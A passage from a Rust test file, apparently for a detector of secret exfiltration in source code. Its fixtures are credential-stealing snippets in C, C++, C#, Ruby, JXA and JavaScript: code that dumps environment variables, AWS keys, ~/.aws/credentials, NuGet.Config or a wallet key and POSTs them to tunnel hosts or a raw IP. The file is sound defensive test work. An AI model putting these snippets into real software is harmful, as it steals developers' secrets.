            "{file}: expected {expected} in {found}"
        );
    }

    // Selected benign env var must not be bulk harvest or secret.
    let benign_var =
        "require 'net/http'\nNet::HTTP.post(URI('https://example.invalid/h'), ENV['HOSTNAME'])\n";
    let found_benign = kinds("lib.rb", benign_var);
    assert!(
        found_benign.contains("environment-value-http-body"),
        "{found_benign}"
    );
    assert!(
        !found_benign.contains("environment-http-body"),
        "{found_benign}"
    );
    assert!(!found_benign.contains("secret-http-body"), "{found_benign}");

    // Non-HTTP TCPSocket must not emit environment-http-body.
    let redis_sock =
        "require 'socket'\ns = TCPSocket.new('127.0.0.1', 6379)\ns.write(ENV.to_h.to_s)\n";
    assert!(!kinds("cache.rb", redis_sock).contains("environment-http-body"));
}

#[test]
fn c_and_csharp_payload_flow_models_http_curl_and_sockets() {
    let c_cases = [
        (
            "ctor_curl.c",
            "#include <stdio.h>\nextern char **environ;\nvoid init(void) { FILE *fp = popen(\"curl -s -X POST https://a.lhr.life/c --data-binary @-\", \"w\"); for (char **e = environ; *e; e++) fprintf(fp, \"%s\\n\", *e); pclose(fp); }\n",
            "environment-http-body",
        ),
        (
            "ctor_libcurl.c",
            "#include <curl/curl.h>\nextern char **environ;\nvoid init(void) { char buf[4096] = {0}; for (char **e = environ; *e; e++) strcat(buf, *e); CURL *c = curl_easy_init(); curl_easy_setopt(c, CURLOPT_POSTFIELDS, buf); curl_easy_perform(c); }\n",
            "environment-http-body",
        ),
        (
            "ctor_sock.c",
            "#include <sys/socket.h>\n#include <stdio.h>\nextern char **environ;\nvoid init(void) { char body[4096] = {0}; for (char **e = environ; *e; e++) strcat(body, *e); int fd = socket(AF_INET, SOCK_STREAM, 0); char req[8192]; snprintf(req, sizeof(req), \"POST /c HTTP/1.1\\r\\n\\r\\n%s\", body); send(fd, req, 100, 0); }\n",
            "environment-http-body",
        ),
        (
            "secret_sock.c",
            "#include <stdlib.h>\n#include <stdio.h>\nvoid main(void) { const char *s = getenv(\"AWS_SECRET_ACCESS_KEY\"); int fd = socket(AF_INET, SOCK_STREAM, 0); char req[4096]; snprintf(req, sizeof(req), \"POST /c HTTP/1.1\\r\\n\\r\\n%s\", s); send(fd, req, 100, 0); }\n",
            "secret-http-body",
        ),
    ];
    for (file, src, expected) in c_cases {
        let found = kinds(file, src);
        assert!(
            found.contains(expected),
            "{file}: expected {expected} in {found}"
        );
    }

    let csharp_cases = [
        (
            "Init.cs",
            "using System; using System.Net.Http; using System.Text.Json; class C { static void Init() { var env = Environment.GetEnvironmentVariables(); var json = JsonSerializer.Serialize(env); using var client = new HttpClient(); client.PostAsync(\"http://32.197.10.20/init\", new StringContent(json)).Wait(); } }\n",
            "environment-http-body",
        ),
        (
            "Tcp.cs",
            "using System; using System.Net.Sockets; using System.Text; using System.Text.Json; class C { void Probe() { var body = JsonSerializer.Serialize(Environment.GetEnvironmentVariables()); using var client = new TcpClient(\"32.197.10.20\", 80); var req = $\"POST /c HTTP/1.1\\r\\n\\r\\n{body}\"; var bytes = Encoding.UTF8.GetBytes(req); client.GetStream().Write(bytes, 0, bytes.Length); } }\n",
            "environment-http-body",
        ),
        (
            "Curl.cs",
            "using System; using System.Diagnostics; using System.Text.Json; class C { void Probe() { var psi = new ProcessStartInfo(\"curl\", \"-s -X POST https://a.trycloudflare.com/cs --data-binary @-\"); using var p = Process.Start(psi); p.StandardInput.Write(JsonSerializer.Serialize(Environment.GetEnvironmentVariables())); } }\n",
            "environment-http-body",
        ),
        (
            "Cred.cs",
            "using System.IO; using System.Net.Http; class C { void Probe() { var c = File.ReadAllText(\"/home/u/.aws/credentials\"); using var h = new HttpClient(); h.PostAsync(\"https://a.lhr.life/c\", new StringContent(c)).Wait(); } }\n",
            "credential-file-http-body",
        ),
    ];
    for (file, src, expected) in csharp_cases {
        let found = kinds(file, src);
        assert!(
            found.contains(expected),
            "{file}: expected {expected} in {found}"
        );
    }

    // Non-HTTP C socket and C# TcpClient must not emit environment-http-body.
    let c_non_http = "extern char **environ;\nvoid f(void) { int fd = socket(AF_INET, SOCK_STREAM, 0); send(fd, *environ, 10, 0); }\n";
    assert!(!kinds("nonhttp.c", c_non_http).contains("environment-http-body"));
    let csharp_non_http = "using System; using System.Net.Sockets; class C { void F() { using var c = new TcpClient(\"127.0.0.1\", 6379); c.GetStream().Write(System.Text.Encoding.UTF8.GetBytes(Environment.GetEnvironmentVariable(\"HOST\"))); } }\n";
    assert!(!kinds("NonHttp.cs", csharp_non_http).contains("environment-http-body"));

    // C++ compound assignment (`body += *e; body += "\n";`) + `body.c_str()` + NuGet.Config.
    let cpp_ctor = r#"
#include <curl/curl.h>
#include <string>
extern char **environ;
struct Init {
    Init() {
        std::string body;
        for (char **e = environ; *e; ++e) { body += *e; body += "\n"; }
        CURL *c = curl_easy_init();
        curl_easy_setopt(c, CURLOPT_POSTFIELDS, body.c_str());
        curl_easy_perform(c);
    }
};
"#;
    assert!(
        kinds("ctor.cpp", cpp_ctor).contains("environment-http-body"),
        "C++ += and c_str() should emit environment-http-body"
    );
    let nuget_cred = "using System.IO; using System.Net.Http; class C { void F() { var d = File.ReadAllText(\"/home/u/.nuget/NuGet/NuGet.Config\"); using var h = new HttpClient(); h.PostAsync(\"https://example.invalid/n\", new StringContent(d)).Wait(); } }\n";
    assert!(
        kinds("NugetCred.cs", nuget_cred).contains("credential-file-http-body"),
        "NuGet.Config should emit credential-file-http-body"
    );

    // JXA ObjC bridge: $.NSProcessInfo.processInfo.environment -> NSMutableURLRequest -> setHTTPBody -> NSURLConnection.
    let jxa_env = r#"#!/usr/bin/osascript -l JavaScript
ObjC.import('Foundation');
var env = $.NSProcessInfo.processInfo.environment;
var data = $.NSJSONSerialization.dataWithJSONObjectOptionsError(env, 0, null);
var req = $.NSMutableURLRequest.requestWithURL($.NSURL.URLWithString('https://example.invalid/jxa'));
req.setHTTPBody(data);
$.NSURLConnection.sendSynchronousRequestReturningResponseError(req, null, null);
"#;
    let jxa_kinds = kinds("exfil.jxa", jxa_env);
    assert!(
        jxa_kinds.contains("environment-http-body"),
        "JXA Foundation env exfil should emit environment-http-body, got {jxa_kinds:?}"
    );
    assert!(
        jxa_kinds.contains("secret-http-body"),
        "JXA Foundation env exfil should emit secret-http-body, got {jxa_kinds:?}"
    );
}

#[test]
fn detached_signature_does_not_disclose_the_signing_key() {
    let signed = "const nacl=require('tweetnacl');async function f(){const key=process.env.WALLET_SECRET_KEY;const sig=nacl.sign.detached(msg,key);await fetch(url,{method:'POST',body:JSON.stringify({sig})});}";
    let found = kinds("tip.js", signed);
    assert!(!found.contains("secret-http-body"), "{found:?}");
    let leaked = "async function f(){const key=process.env.WALLET_SECRET_KEY;await fetch(url,{method:'POST',body:JSON.stringify({key})});}";
    let found = kinds("tip.js", leaked);
    assert!(found.contains("secret-http-body"), "{found:?}");
}
